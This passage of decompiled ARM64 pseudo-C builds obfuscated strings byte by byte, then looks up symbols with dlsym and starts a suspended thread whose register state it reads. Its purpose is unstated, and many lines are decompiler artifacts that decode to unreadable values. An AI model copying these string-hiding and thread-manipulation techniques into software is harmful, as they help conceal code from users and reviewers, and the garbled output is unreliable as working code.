    *(uint8_t *)(0x101fa2240 + 0x2) = (0x2 & ~ 0x33) | 0x31 ^ 0x45;  /* 0x1013d7e0c */
    *(uint8_t *)(0x101fa2240 + 0x3) = 0x65;  /* 0x1013d7e1c */
    *(uint8_t *)(0x101fa2240 + 0x4) = 0x72;  /* 0x1013d7e30 */
    *(uint8_t *)(0x101fa2240 + 0x5) = 0x2d;  /* 0x1013d7e40 */
    *(uint8_t *)(0x101fa2240 + 0x6) = (0x7e & ~ 0xf2) | 0x80;  /* 0x1013d7e5c */
    *(uint8_t *)(0x101fa2240 + 0x7) = (0x3e & ~ 0x56) | 0x40;  /* 0x1013d7e74 */
    *(uint8_t *)(0x101fa2240 + 0x8) = 0x67;  /* 0x1013d7e88 */
    *(uint8_t *)(0x101fa2240 + 0x9) = 0x72;  /* 0x1013d7e98 */
    *(uint8_t *)(0x101fa2240 + 0xa) = (0x86 & ~ 0x2e) | 0x28 ^ 0xcd;  /* 0x1013d7ebc */
    *(uint8_t *)(0x101fa2240 + 0xb) = 0xeeeeee64;  /* 0x1013d7ec8 */
    *(uint8_t *)(0x101fa2240 + 0xc) = 0xf3 & (0x9e | ~ 0xb3);  /* 0x1013d7ef0 */
    *(uint8_t *)(0x101fa2240 + 0xd) = 0x79;  /* 0x1013d7f08 */
    *(uint8_t *)(0x101fa2240 + 0xe) = 0x73;  /* 0x1013d7f1c */
    *(uint8_t *)(0x101fa2240 + 0xf) = 0x74;  /* 0x1013d7f2c */
    *(uint8_t *)(0x101fa2240 + 0x10) = 0x69;  /* 0x1013d7f3c */
    *(uint8_t *)(0x101fa2240 + 0x11) = 0x6f;  /* 0x1013d7f4c */
    *(uint8_t *)(0x101fa2240 + 0x12) = 0x6e;  /* 0x1013d7f5c */
    *(uint8_t *)(0x101fa2240 + 0x13) = (0x84 & ~ 0xf7) | 0x73;  /* 0x1013d7f78 */
    *(uint8_t *)(0x101fa2240 + 0x14) = (0x94 & ~ 0x76) | 0x62 ^ 0xe2;  /* 0x1013d7fa0 */
    *(uint8_t *)(0x101fa2200) = 0x61;  /* 0x1013d7fc0 */
    *(uint8_t *)(0x101fa2200 + 0x1) = 0x8 | (0xb3 & ~ 0x2a);  /* 0x1013d7fe4 */
    *(uint8_t *)(0x101fa2200 + 0x2) = 0x74;  /* 0x1013d7ff4 */
    *(uint8_t *)(0x101fa2200 + 0x3) = 0x65;  /* 0x1013d8004 */
    *(uint8_t *)(0x101fa2200 + 0x4) = 0x72;  /* 0x1013d8010 */
    *(uint8_t *)(0x101fa2200 + 0x5) = 0x7d;  /* 0x1013d8028 */
    *(uint8_t *)(0x101fa2200 + 0x6) = 0x9c & (0x6b | ~ 0x18);  /* 0x1013d8040 */
    *(uint8_t *)(0x101fa2200 + 0x7) = 0x74;  /* 0x1013d8050 */
    *(uint8_t *)(0x101fa2200 + 0x8) = 0x61;  /* 0x1013d8060 */
    *(uint8_t *)(0x101fa2200 + 0x9) = 0x63;  /* 0x1013d806c */
    *(uint8_t *)(0x101fa2200 + 0xa) = 0x6b;  /* 0x1013d807c */
    *(uint8_t *)(0x101fa2200 + 0xb) = 0x2d;  /* 0x1013d808c */
    *(uint8_t *)(0x101fa2200 + 0xc) = 0x77;  /* 0x1013d80a0 */
    *(uint8_t *)(0x101fa2200 + 0xd) = 0x8e;  /* 0x1013d80c0 */
    *(uint8_t *)(0x101fa2200 + 0xe) = 0x7d;  /* 0x1013d80d8 */
    *(uint8_t *)(0x101fa2200 + 0xf) = 0x70;  /* 0x1013d80e4 */
    *(uint8_t *)(0x101fa2200 + 0x10) = 0x2d;  /* 0x1013d80fc */
    *(uint8_t *)(0x101fa2200 + 0x11) = 0x66;  /* 0x1013d810c */
    *(uint8_t *)(0x101fa2200 + 0x12) = 0x6f;  /* 0x1013d8124 */
    *(uint8_t *)(0x101fa2200 + 0x13) = 0x6e;  /* 0x1013d8134 */
    *(uint8_t *)(0x101fa2200 + 0x14) = 0x61;  /* 0x1013d8144 */
    *(uint8_t *)(0x101fa2200 + 0x15) = 0xffffffffffffffed;  /* 0x1013d8158 */
    *(uint8_t *)(0x101fa2200 + 0x16) = 0x0;  /* 0x1013d8170 */
    *(uint8_t *)(0x101fa22c0) = (0xb9 & ~ 0xd0) | 0x40;  /* 0x1013d8194 */
    *(uint8_t *)(0x101fa22c0 + 0x1) = 0x4f;  /* 0x1013d81a8 */
    *(uint8_t *)(0x101fa22c0 + 0x2) = (0x54 | ~ 0xf8) & 0xfb;  /* 0x1013d81c4 */
    *(uint8_t *)(0x101fa22c0 + 0x3) = (0x60 & ~ 0x51) | 0x11;  /* 0x1013d81dc */
    *(uint8_t *)(0x101fa22c0 + 0x4) = 0xfffffffffffffff7;  /* 0x1013d81f0 */
    *(uint8_t *)(0x101fa22c0 + 0x5) = (0x10 & ~ 0x30) | 0x20;  /* 0x1013d8208 */
    *(uint8_t *)(0x101fa22c0 + 0x6) = 0x73;  /* 0x1013d8218 */
    *(uint8_t *)(0x101fa22c0 + 0x7) = 0x65;  /* 0x1013d8224 */
    *(uint8_t *)(0x101fa22c0 + 0x8) = (0x25 & ~ 0x51) | 0x50;  /* 0x1013d823c */
    *(uint8_t *)(0x101fa22c0 + 0x9) = 0x45;  /* 0x1013d8248 */
    *(uint8_t *)(0x101fa22c0 + 0xa) = (0x61 & ~ 0x19) | 0x18;  /* 0x1013d8260 */
    *(uint8_t *)(0x101fa22c0 + 0xb) = 0xffffff63;  /* 0x1013d826c */
    *(uint8_t *)(0x101fa22c0 + 0xc) = 0x65;  /* 0x1013d827c */
    *(uint8_t *)(0x101fa22c0 + 0xd) = 0x43;  /* 0x1013d829c */
    *(uint8_t *)(0x101fa22c0 + 0xe) = 0xed;  /* 0x1013d82b4 */
    *(uint8_t *)(0x101fa22c0 + 0xf) = 0x69;  /* 0x1013d82c0 */
    *(uint8_t *)(0x101fa22c0 + 0x10) = 0xb1 & (0x4e | ~ 0x21);  /* 0x1013d82dc */
    *(uint8_t *)(0x101fa22c0 + 0x11) = (0x71 & ~ 0x19) | 0x8 ^ 0x6;  /* 0x1013d82fc */
    *(uint8_t *)(0x101fa22c0 + 0x12) = 0x50;  /* 0x1013d8308 */
    *(uint8_t *)(0x101fa22c0 + 0x13) = 0x6f;  /* 0x1013d8314 */
    *(uint8_t *)(0x101fa22c0 + 0x14) = 0x72;  /* 0x1013d8324 */
    *(uint8_t *)(0x101fa22c0 + 0x15) = 0x74;  /* 0x1013d8334 */
    *(uint8_t *)(0x101fa22c0 + 0x16) = (0xc9 & ~ 0xe9) | 0x20;  /* 0x1013d8350 */
    *(uint8_t *)(0x101fa22c0 + 0x17) = 0x66;  /* 0x1013d835c */
    *(uint8_t *)(0x101fa22c0 + 0x18) = 0x61;  /* 0x1013d836c */
    *(uint8_t *)(0x101fa22c0 + 0x19) = 0x69;  /* 0x1013d837c */
    *(uint8_t *)(0x101fa22c0 + 0x1a) = 0x7e;  /* 0x1013d8394 */
    *(uint8_t *)(0x101fa22c0 + 0x1b) = 0xa | (0xb4 & ~ 0x2e);  /* 0x1013d83b0 */
    *(uint8_t *)(0x101fa22c0 + 0x1c) = 0x7d;  /* 0x1013d83c4 */
    *(uint8_t *)(0x101fa22c0 + 0x1d) = 0xd7;  /* 0x1013d83e0 */
    *(uint8_t *)(0x101fa22c0 + 0x1e) = 0x62;  /* 0x1013d83ec */
    *(uint8_t *)(0x101fa22c0 + 0x1f) = 0x7d;  /* 0x1013d8408 */
    *(uint8_t *)(0x101fa22c0 + 0x20) = 0xffffffffffffffff;  /* 0x1013d841c */
    *(uint8_t *)(0x101fa22c0 + 0x21) = 0xffffff6f;  /* 0x1013d8428 */
    *(uint8_t *)(0x101fa22c0 + 0x22) = 0x7f;  /* 0x1013d843c */
    *(uint8_t *)(0x101fa22c0 + 0x23) = 0x67;  /* 0x1013d8450 */
    *(uint8_t *)(0x101fa22c0 + 0x24) = 0x20;  /* 0x1013d845c */
    *(uint8_t *)(0x101fa22c0 + 0x25) = 0x66;  /* 0x1013d846c */
    *(uint8_t *)(0x101fa22c0 + 0x26) = (0x48 & ~ 0x21) | 0x21;  /* 0x1013d8488 */
    *(uint8_t *)(0x101fa22c0 + 0x27) = 0xffffff72;  /* 0x1013d8494 */
    *(uint8_t *)(0x101fa22c0 + 0x28) = 0x73;  /* 0x1013d84a4 */
    *(uint8_t *)(0x101fa22c0 + 0x29) = (0x6a | ~ 0xe1) & 0xf5;  /* 0x1013d84bc */
    *(uint8_t *)(0x101fa22c0 + 0x2a) = 0xc0;  /* 0x1013d84d8 */
    *(uint8_t *)(0x101fa22c0 + 0x2b) = 0x65;  /* 0x1013d84ec */
    *(uint8_t *)(0x101fa22c0 + 0x2c) = 0xffffffffffffffff;  /* 0x1013d8500 */
    *(uint8_t *)(0x101fa22c0 + 0x2d) = (0x2b & ~ 0x48) | 0x40;  /* 0x1013d851c */
    *(uint8_t *)(0x101fa22c0 + 0x2e) = 0x65;  /* 0x1013d852c */
    *(uint8_t *)(0x101fa22c0 + 0x2f) = 0x70;  /* 0x1013d8538 */
    *(uint8_t *)(0x101fa22c0 + 0x30) = 0x74;  /* 0x1013d854c */
    *(uint8_t *)(0x101fa22c0 + 0x31) = 0x69;  /* 0x1013d855c */
    *(uint8_t *)(0x101fa22c0 + 0x32) = 0x7f;  /* 0x1013d8570 */
    *(uint8_t *)(0x101fa22c0 + 0x33) = 0x6e;  /* 0x1013d857c */
    *(uint8_t *)(0x101fa22c0 + 0x34) = 0x70;  /* 0x1013d8594 */
    *(uint8_t *)(0x101fa22c0 + 0x35) = 0x7c;  /* 0x1013d85a8 */
    *(uint8_t *)(0x101fa22c0 + 0x36) = 0x7 | (0xb0 & ~ 0x27);  /* 0x1013d85c8 */
    *(uint8_t *)(0x101fa22c0 + 0x37) = 0x72;  /* 0x1013d85d4 */
    *(uint8_t *)(0x101fa22c0 + 0x38) = (0x79 & ~ 0x1c) | 0x4;  /* 0x1013d85e8 */
    *(uint8_t *)(0x101fa22c0 + 0x39) = 0x75;  /* 0x1013d8600 */
    *(uint8_t *)(0x101fa22c0 + 0x3a) = (0x96 & ~ 0xf2) | 0x60;  /* 0x1013d861c */
    *(uint8_t *)(0x101fa22c0 + 0x3b) = 0x7d;  /* 0x1013d8630 */
    *(uint8_t *)(0x101fa22c0 + 0x3c) = 0x30;  /* 0x1013d8640 */
    *(uint8_t *)(0x101fa22c0 + 0x3d) = 0x7 | (0x90 & ~ 0x17);  /* 0x1013d865c */
    *(uint8_t *)(0x101fa22c0 + 0x3e) = (0x21 & ~ 0x5) | 0x4 ^ 0x1;  /* 0x1013d867c */
    *(uint8_t *)(0x101fa22c0 + 0x3f) = 0xffffff6c;  /* 0x1013d8688 */
    *(uint8_t *)(0x101fa22c0 + 0x40) = 0x6e;  /* 0x1013d86a0 */
    *(uint8_t *)(0x101fa22c0 + 0x41) = 0xff & (0x85 | ~ 0xfd);  /* 0x1013d86bc */
    *(uint8_t *)(0x101fa22c0 + 0x42) = (0x78 & ~ 0x58) | 0x0;  /* 0x1013d86d4 */
    *(uint8_t *)(0x101fa22c0 + 0x43) = 0x68;  /* 0x1013d86e0 */
    *(uint8_t *)(0x101fa22c0 + 0x44) = 0x65;  /* 0x1013d86f0 */
    *(uint8_t *)(0x101fa22c0 + 0x45) = 0x6c;  /* 0x1013d86fc */
    *(uint8_t *)(0x101fa22c0 + 0x46) = 0xaf & (0x54 | ~ 0x24);  /* 0x1013d8714 */
    *(uint8_t *)(0x101fa22c0 + 0x47) = 0x7d;  /* 0x1013d8728 */
    *(uint8_t *)(0x101fa22c0 + 0x48) = 0x72;  /* 0x1013d8738 */
    *(uint8_t *)(0x101fa22c0 + 0x49) = (0x2c & ~ 0x8f) | 0x83 ^ 0x9e;  /* 0x1013d875c */
    *(uint8_t *)(0x101fa22c0 + 0x4a) = 0x30;  /* 0x1013d8768 */
    *(uint8_t *)(0x101fa22c0 + 0x4b) = 0xdddddd78;  /* 0x1013d8774 */
    *(uint8_t *)(0x101fa22c0 + 0x4c) = (0x98 & ~ 0xbd) | 0x25;  /* 0x1013d8790 */
    *(uint8_t *)(0x101fa22c0 + 0x4d) = 0x6c;  /* 0x1013d87a0 */
    *(uint8_t *)(0x101fa22c0 + 0x4e) = 0xe3;  /* 0x1013d87bc */
    *(uint8_t *)(0x101fa22c0 + 0x4f) = 0x78;  /* 0x1013d87cc */
    *(uint8_t *)(0x101fa22c0 + 0x50) = 0x55;  /* 0x1013d87e8 */
    *(uint8_t *)(0x101fa21c0) = (0x78 & ~ 0x19) | 0x1;  /* 0x1013d8804 */
    *(uint8_t *)(0x101fa21c0 + 0x1) = (0x39 & ~ 0x5f) | 0x46;  /* 0x1013d881c */
    *(uint8_t *)(0x101fa21c0 + 0x2) = 0x74;  /* 0x1013d8828 */
    *(uint8_t *)(0x101fa21c0 + 0x3) = 0x65;  /* 0x1013d883c */
    *(uint8_t *)(0x101fa21c0 + 0x4) = 0x72;  /* 0x1013d8848 */
    *(uint8_t *)(0x101fa21c0 + 0x5) = 0x2d;  /* 0x1013d8854 */
    *(uint8_t *)(0x101fa21c0 + 0x6) = (0x1d & ~ 0x6e) | 0x62;  /* 0x1013d886c */
    *(uint8_t *)(0x101fa21c0 + 0x7) = 0x7e;  /* 0x1013d8880 */
    *(uint8_t *)(0x101fa21c0 + 0x8) = 0x65;  /* 0x1013d8894 */
    *(uint8_t *)(0x101fa21c0 + 0x9) = 0x63;  /* 0x1013d88a0 */
    *(uint8_t *)(0x101fa21c0 + 0xa) = 0xffffff6b;  /* 0x1013d88ac */
    *(uint8_t *)(0x101fa21c0 + 0xb) = 0x2d;  /* 0x1013d88b8 */
    *(uint8_t *)(0x101fa21c0 + 0xc) = 0x73;  /* 0x1013d88c4 */
    *(uint8_t *)(0x101fa21c0 + 0xd) = 0x33;  /* 0x1013d88dc */
    *(uint8_t *)(0x101fa21c0 + 0xe) = 0x61;  /* 0x1013d88ec */
    *(uint8_t *)(0x101fa21c0 + 0xf) = 0x8f;  /* 0x1013d88f8 */
    *(uint8_t *)(0x101fa21c0 + 0x10) = 0x51;  /* 0x1013d8910 */
    *(uint8_t *)(0x101fa2150) = 0x6b;  /* 0x1013d8934 */
    *(uint8_t *)(0x101fa2150 + 0x1) = 0x4f;  /* 0x1013d8940 */
    *(uint8_t *)(0x101fa2150 + 0x2) = 0xed & (0x3a | ~ 0x69);  /* 0x1013d895c */
    *(uint8_t *)(0x101fa2150 + 0x3) = (0x4c | ~ 0x82) & 0xb3;  /* 0x1013d8974 */
    *(uint8_t *)(0x101fa2150 + 0x4) = (0xbd & ~ 0xe5) | 0x40 ^ 0x6e;  /* 0x1013d898c */
    *(uint8_t *)(0x101fa2150 + 0x5) = 0x20;  /* 0x1013d8998 */
    *(uint8_t *)(0x101fa2150 + 0x6) = (0x41 & ~ 0x4e) | 0xe ^ 0x7c;  /* 0x1013d89b8 */
    *(uint8_t *)(0x101fa2150 + 0x7) = 0xffffffffffffffff;  /* 0x1013d89cc */
    /* 0x1013d89dc: bfxil w9, w8, #0, #1 */
    *(uint8_t *)(0x101fa2150 + 0x8) = (0xfe & ~ 0xf6) ^ 0x7c;  /* 0x1013d89e4 */
    *(uint8_t *)(0x101fa2150 + 0x9) = 0x45;  /* 0x1013d89f4 */
    *(uint8_t *)(0x101fa2150 + 0xa) = 0xe1;  /* 0x1013d8a10 */
    *(uint8_t *)(0x101fa2150 + 0xb) = 0x7f;  /* 0x1013d8a24 */
    *(uint8_t *)(0x101fa2150 + 0xc) = 0xde;  /* 0x1013d8a3c */
    *(uint8_t *)(0x101fa2150 + 0xd) = 0x70;  /* 0x1013d8a4c */
    *(uint8_t *)(0x101fa2150 + 0xe) = (0xba & ~ 0xce) | 0x44;  /* 0x1013d8a68 */
    *(uint8_t *)(0x101fa2150 + 0xf) = 0x6f;  /* 0x1013d8a80 */
    *(uint8_t *)(0x101fa2150 + 0x10) = 0x7f;  /* 0x1013d8a94 */
    *(uint8_t *)(0x101fa2150 + 0x11) = (0xec & ~ 0x82) | 0x2;  /* 0x1013d8aac */
    *(uint8_t *)(0x101fa2150 + 0x12) = 0x50;  /* 0x1013d8ab8 */
    *(uint8_t *)(0x101fa2150 + 0x13) = 0x6f;  /* 0x1013d8ac8 */
    *(uint8_t *)(0x101fa2150 + 0x14) = 0x72;  /* 0x1013d8ad8 */
    *(uint8_t *)(0x101fa2150 + 0x15) = 0x74;  /* 0x1013d8ae8 */
    *(uint8_t *)(0x101fa2150 + 0x16) = 0x20;  /* 0x1013d8af4 */
    *(uint8_t *)(0x101fa2150 + 0x17) = 0x68;  /* 0x1013d8b00 */
    *(uint8_t *)(0x101fa2150 + 0x18) = 0x65;  /* 0x1013d8b10 */
    *(uint8_t *)(0x101fa2150 + 0x19) = 0x6c;  /* 0x1013d8b1c */
    *(uint8_t *)(0x101fa2150 + 0x1a) = 0xeeeeee70;  /* 0x1013d8b28 */
    *(uint8_t *)(0x101fa2150 + 0x1b) = (0x58 & ~ 0x3d) | 0x25;  /* 0x1013d8b44 */
    *(uint8_t *)(0x101fa2150 + 0x1c) = 0x11111172;  /* 0x1013d8b50 */
    *(uint8_t *)(0x101fa2150 + 0x1d) = 0x20;  /* 0x1013d8b5c */
    *(uint8_t *)(0x101fa2150 + 0x1e) = 0x74;  /* 0x1013d8b6c */
    *(uint8_t *)(0x101fa2150 + 0x1f) = 0xf1;  /* 0x1013d8b88 */
    *(uint8_t *)(0x101fa2150 + 0x20) = 0x8d;  /* 0x1013d8b94 */
    *(uint8_t *)(0x101fa2150 + 0x21) = 0x0 | (0x9a & ~ 0x0);  /* 0x1013d8bb0 */
    *(uint8_t *)(0x101fa2150 + 0x22) = 0x61;  /* 0x1013d8bc0 */
    *(uint8_t *)(0x101fa2150 + 0x23) = 0x64;  /* 0x1013d8bcc */
    *(uint8_t *)(0x101fa2150 + 0x24) = 0x5f;  /* 0x1013d8bdc */
    *(uint8_t *)(0x101fa2150 + 0x25) = 0x81 | (0x7e & ~ 0xf3);  /* 0x1013d8bf8 */
    *(uint8_t *)(0x101fa2150 + 0x26) = 0x82;  /* 0x1013d8c10 */
    *(uint8_t *)(0x101fa2150 + 0x27) = 0xffffff73;  /* 0x1013d8c1c */
    *(uint8_t *)(0x101fa2150 + 0x28) = 0x2;  /* 0x1013d8c3c */
    *(uint8_t *)(0x101fa2150 + 0x29) = (0x3e & ~ 0x53) | 0x41;  /* 0x1013d8c54 */
    *(uint8_t *)(0x101fa2150 + 0x2a) = (0x52 & ~ 0x85) | 0x85 ^ 0xb2;  /* 0x1013d8c70 */
    *(uint8_t *)(0x101fa2150 + 0x2b) = 0x20;  /* 0x1013d8c80 */
    *(uint8_t *)(0x101fa2150 + 0x2c) = 0x77;  /* 0x1013d8c94 */
    *(uint8_t *)(0x101fa2150 + 0x2d) = 0x61;  /* 0x1013d8ca0 */
    *(uint8_t *)(0x101fa2150 + 0x2e) = 0x69;  /* 0x1013d8cac */
    *(uint8_t *)(0x101fa2150 + 0x2f) = (0x3b & ~ 0x57) | 0x44;  /* 0x1013d8cc8 */
    *(uint8_t *)(0x101fa2150 + 0x30) = 0x65;  /* 0x1013d8cd8 */
    *(uint8_t *)(0x101fa2150 + 0x31) = 0xffffff64;  /* 0x1013d8ce4 */
    *(uint8_t *)(0x101fa2150 + 0x32) = 0x20;  /* 0x1013d8cf0 */
    *(uint8_t *)(0x101fa2150 + 0x33) = 0x74;  /* 0x1013d8cfc */
    *(uint8_t *)(0x101fa2150 + 0x34) = 0x96 | (0x61 & ~ 0xf6);  /* 0x1013d8d18 */
    *(uint8_t *)(0x101fa2150 + 0x35) = (0x4d & ~ 0x7c) | 0x30 ^ 0x43;  /* 0x1013d8d34 */
    *(uint8_t *)(0x101fa2150 + 0x36) = 0xbb & (0xdc | ~ 0xb9);  /* 0x1013d8d54 */
    *(uint8_t *)(0x101fa2150 + 0x37) = (0xde & ~ 0x85) | 0x1 ^ 0x3a;  /* 0x1013d8d6c */
    *(uint8_t *)(0x101fa2150 + 0x38) = 0x84;  /* 0x1013d8d88 */
    *(uint8_t *)(0x101fa2150 + 0x39) = 0x3f;  /* 0x1013d8d9c */
    *(uint8_t *)(0x101fa2150 + 0x3a) = 0x30;  /* 0x1013d8da8 */
    *(uint8_t *)(0x101fa2150 + 0x3b) = 0x22222278;  /* 0x1013d8db4 */
    *(uint8_t *)(0x101fa2150 + 0x3c) = 0x25;  /* 0x1013d8dc0 */
    *(uint8_t *)(0x101fa2150 + 0x3d) = 0x6c;  /* 0x1013d8dd0 */
    *(uint8_t *)(0x101fa2150 + 0x3e) = 0x6c;  /* 0x1013d8ddc */
    *(uint8_t *)(0x101fa2150 + 0x3f) = 0x7e;  /* 0x1013d8df0 */
    *(uint8_t *)(0x101fa2150 + 0x40) = 0x0;  /* 0x1013d8dfc */
    *(uint8_t *)(0x101fa20e8) = 0x78;  /* 0x1013d8e20 */
    *(uint8_t *)(0x101fa20e8 + 0x1) = 0x74;  /* 0x1013d8e2c */
    *(uint8_t *)(0x101fa20e8 + 0x2) = (0xe6 & ~ 0x8e) | 0x8;  /* 0x1013d8e48 */
    *(uint8_t *)(0x101fa20e8 + 0x3) = 0x7e;  /* 0x1013d8e5c */
    *(uint8_t *)(0x101fa20e8 + 0x4) = 0x75;  /* 0x1013d8e70 */
    *(uint8_t *)(0x101fa20e8 + 0x5) = 0xffffff61;  /* 0x1013d8e7c */
    *(uint8_t *)(0x101fa20e8 + 0x6) = 0x64;  /* 0x1013d8e8c */
    *(uint8_t *)(0x101fa20e8 + 0x7) = (0x9 & ~ 0x5) | 0x4 ^ 0x53;  /* 0x1013d8eb0 */
    *(uint8_t *)(0x101fa20e8 + 0x8) = (0xb8 | ~ 0x22) & 0x67;  /* 0x1013d8ecc */
    *(uint8_t *)(0x101fa20e8 + 0x9) = (0x10 & ~ 0x68) | 0x68;  /* 0x1013d8ee4 */
    *(uint8_t *)(0x101fa20e8 + 0xa) = (0x74 | ~ 0xe2) & 0xeb;  /* 0x1013d8ef8 */
    *(uint8_t *)(0x101fa20e8 + 0xb) = 0x75;  /* 0x1013d8f14 */
    *(uint8_t *)(0x101fa20e8 + 0xc) = (0x4 & ~ 0x4) | 0x0;  /* 0x1013d8f2c */
    *(uint8_t *)(0x101fa20c0) = 0x74;  /* 0x1013d8f48 */
    *(uint8_t *)(0x101fa20c0 + 0x1) = (0x6d & ~ 0x5) | 0x0;  /* 0x1013d8f64 */
    *(uint8_t *)(0x101fa20c0 + 0x2) = 0x72;  /* 0x1013d8f74 */
    *(uint8_t *)(0x101fa20c0 + 0x3) = 0x65;  /* 0x1013d8f84 */
    *(uint8_t *)(0x101fa20c0 + 0x4) = 0xdf & (0xb0 | ~ 0xd1);  /* 0x1013d8fa4 */
    *(uint8_t *)(0x101fa20c0 + 0x5) = 0x64;  /* 0x1013d8fb0 */
    *(uint8_t *)(0x101fa20c0 + 0x6) = 0x5f;  /* 0x1013d8fbc */
    *(uint8_t *)(0x101fa20c0 + 0x7) = 0xffffff73;  /* 0x1013d8fc8 */
    *(uint8_t *)(0x101fa20c0 + 0x8) = 0x65;  /* 0x1013d8fd8 */
    *(uint8_t *)(0x101fa20c0 + 0x9) = 0x74;  /* 0x1013d8fe8 */
    *(uint8_t *)(0x101fa20c0 + 0xa) = (0xb & ~ 0x40) | 0x40 ^ 0x14;  /* 0x1013d900c */
    *(uint8_t *)(0x101fa20c0 + 0xb) = 0x75;  /* 0x1013d9020 */
    *(uint8_t *)(0x101fa20c0 + 0xc) = (0x8b & ~ 0xf3) | 0x70;  /* 0x1013d9034 */
    *(uint8_t *)(0x101fa20c0 + 0xd) = 0xfc & (0x9b | ~ 0xf8);  /* 0x1013d9054 */
    *(uint8_t *)(0x101fa20c0 + 0xe) = (0x5c | ~ 0xc6) & 0xe7;  /* 0x1013d9070 */
    *(uint8_t *)(0x101fa20c0 + 0xf) = 0x70;  /* 0x1013d907c */
    *(uint8_t *)(0x101fa20c0 + 0x10) = 0xcf;  /* 0x1013d9094 */
    *(uint8_t *)(0x101fa20c0 + 0x11) = (0xdb & ~ 0xb2) | 0x20;  /* 0x1013d90b0 */
    *(uint8_t *)(0x101fa20c0 + 0x12) = 0x6f;  /* 0x1013d90bc */
    *(uint8_t *)(0x101fa20c0 + 0x13) = 0x6f;  /* 0x1013d90dc */
    *(uint8_t *)(0x101fa20c0 + 0x14) = 0x5f;  /* 0x1013d9104 */
    *(uint8_t *)(0x101fa20c0 + 0x15) = (0x27 & ~ 0x57) | 0x50;  /* 0x1013d9114 */
    *(uint8_t *)(0x101fa20c0 + 0x16) = 0x6f;  /* 0x1013d9128 */
    *(uint8_t *)(0x101fa20c0 + 0x17) = 0x7b;  /* 0x1013d913c */
    *(uint8_t *)(0x101fa20c0 + 0x18) = 0x77;  /* 0x1013d9154 */
    *(uint8_t *)(0x101fa20c0 + 0x19) = 0x80 | (0x3d & ~ 0xb1);  /* 0x1013d9160 */
    *(uint8_t *)(0x101fa20c0 + 0x1a) = 0x35;  /* 0x1013d9178 */
    *(uint64_t *)(0x102083f64) = 0x1;  /* 0x1013d9180 */
    id r_91b0 = objc_msgSend(0xf6, 0x65);  /* 0x1013d91b0 */
    uint64_t t_91c0 = (uint64_t)_dlsym(-2, 0x101fa20c0);  /* 0x1013d91c0 */
    uint64_t t_91d4 = (uint64_t)_dlsym(-2, 0x101fa20e8);  /* 0x1013d91d4 */
    /* 0x1013d91dc: ccmp x0, #0, #4, ne */
    *(uint64_t *)(frame + 0x40c) = (t_91c0 != 0x0 ? 1 : 0);  /* 0x1013d91e4 */
    if ((t_91c0 != 0x0 ) goto L_1013d91f8;  /* 0x1013d91f4 */
    goto L_1013d9300;  /* 0x1013d91f4 */
    *(uint64_t *)(frame + 0x0) = 0;  /* 0x1013d91fc */
    uint64_t t_9210 = (uint64_t)_pthread_create_suspended_np(frame + 0x0, 0x0, t_91c0, 0x0);  /* 0x1013d9210 */
    /* 0x1013d921c: ccmp x0, #0, #4, eq */
    *(uint64_t *)(frame + 0x3fc) = (t_9210 != 0x0 ? 1 : 0);  /* 0x1013d9224 */
    if ((t_9210 != 0x0 ) goto L_1013d923c;  /* 0x1013d9234 */
    goto L_1013d9238;  /* 0x1013d9234 */
    goto L_1013d9300;  /* 0x1013d9238 */
L_1013d923c:;
    uint64_t t_9240 = (uint64_t)_pthread_mach_thread_np(*(uint64_t *)(frame + 0x0));  /* 0x1013d9240 */
    *(uint64_t *)(frame + 0x3ec) = (t_9240 == 0x0 ? 1 : 0);  /* 0x1013d924c */
    if ((t_9240 == 0x0 ) goto L_1013d92f4;  /* 0x1013d925c */
    goto L_1013d9260;  /* 0x1013d925c */
    uint64_t t_9264 = sub_101419098(t_9240, 0x0, t_91c0, 0x0, 0xab, 0x90);  /* 0x1013d9264 */
    uint64_t t_926c = sub_1013bdff8(t_9264, t_9240, t_91c0, 0x0, 0xab, 0x90);  /* 0x1013d926c */
    *(uint64_t *)(frame + 0x38) = t_926c;  /* 0x1013d9270 */
    *(uint64_t *)(frame + 0x3cc) = (t_926c == 0x0 ? 1 : 0);  /* 0x1013d927c */
    if ((t_926c == 0x0 ) goto L_1013d92f8;  /* 0x1013d928c */
    goto L_1013d9290;  /* 0x1013d928c */
    /* 0x1013d9290: movi v0.2d, #0000000000000000 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xf0) = q0;  /* 0x1013d9294 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xf8) = q0;  /* 0x1013d9294 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xd0) = q0;  /* 0x1013d9298 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xd8) = q0;  /* 0x1013d9298 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xb0) = q0;  /* 0x1013d929c */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xb8) = q0;  /* 0x1013d929c */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x90) = q0;  /* 0x1013d92a0 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x98) = q0;  /* 0x1013d92a0 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x70) = q0;  /* 0x1013d92a4 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x78) = q0;  /* 0x1013d92a4 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x50) = q0;  /* 0x1013d92a8 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x58) = q0;  /* 0x1013d92a8 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x30) = q0;  /* 0x1013d92ac */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x38) = q0;  /* 0x1013d92ac */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x10) = q0;  /* 0x1013d92b0 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x18) = q0;  /* 0x1013d92b0 */
    *(uint64_t *)((frame + 0x0) - 0x110) = q0;  /* 0x1013d92b4 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x10) = 0x44;  /* 0x1013d92bc */
    uint64_t t_92d0 = (uint64_t)_thread_get_state(t_9240, 0x6, (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10);  /* 0x1013d92d0 */
    *(uint64_t *)(frame + 0x3ac) = (t_92d0 == 0x0 ? 1 : 0);  /* 0x1013d92dc */
    if ((t_92d0 == 0x0 ) goto L_1013d9328;  /* 0x1013d92ec */
    goto L_1013d92f0;  /* 0x1013d92ec */
    goto L_1013d92f8;  /* 0x1013d92f0 */
L_1013d92f4:;
L_1013d92f8:;
    _pthread_cancel(*(uint64_t *)(frame + 0x0));  /* 0x1013d92fc */
L_1013d9300:;
L_1013d9304:;
